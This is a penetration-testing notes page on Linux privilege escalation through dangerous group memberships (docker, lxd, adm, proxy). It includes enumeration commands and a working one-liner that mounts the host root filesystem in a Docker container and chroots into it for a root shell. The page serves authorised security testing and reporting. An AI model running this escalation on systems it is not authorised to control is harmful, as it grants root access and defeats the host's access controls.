---
title: "Linux Group Privileges: Docker, LXD, adm and proxy Abuse"
description: >-
  Linux local group privilege escalation notes for docker, lxd, adm, proxy, logs, host rules, and container abuse.
icon: users
---

# Linux Group Privileges: Docker, LXD, adm and proxy Abuse

Dangerous local group memberships can expose privileged resources without requiring a kernel exploit. Groups such as docker, lxd, adm, or proxy may grant host control, sensitive log access, or configuration paths useful for lateral movement and root escalation.

## Methodology

* Run `id` and `groups` to identify privileged local memberships.
* Map each group to the resource it exposes, such as Docker sockets, LXD containers, logs, or proxy configuration.
* Exploit only the confirmed group path and keep command output for reporting.

## Quick Checks

```bash
id
groups
```

## Docker Group Quick Path

Membership in the `docker` group often grants root-equivalent control over the host because containers can mount the host filesystem.

```bash
id
docker run -it --rm -v /:/mnt alpine chroot /mnt sh
```

<table data-view="cards" data-full-width="false" data-search="false"><thead><tr><th></th><th></th><th></th><th data-hidden data-card-target data-type="content-ref"></th></tr></thead><tbody><tr><td><h3><i class="fa-users" style="color:$primary;">:users:</i></h3></td><td><h4>docker Group Abuse</h4></td><td>User Group (Docker) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="docker-group-linux-privilege-escalation.md">docker-group-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-users" style="color:$primary;">:users:</i></h3></td><td><h4>adm Group Log Access</h4></td><td>User Group (adm) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="adm-group-linux-privilege-escalation.md">adm-group-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-users" style="color:$primary;">:users:</i></h3></td><td><h4>lxd Group Abuse</h4></td><td>User Group (lxd) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="lxd-group-linux-privilege-escalation.md">lxd-group-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-users" style="color:$primary;">:users:</i></h3></td><td><h4>proxy Group Abuse</h4></td><td>User Group (proxy) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="proxy-group-linux-privilege-escalation.md">proxy-group-linux-privilege-escalation.md</a></td></tr></tbody></table>
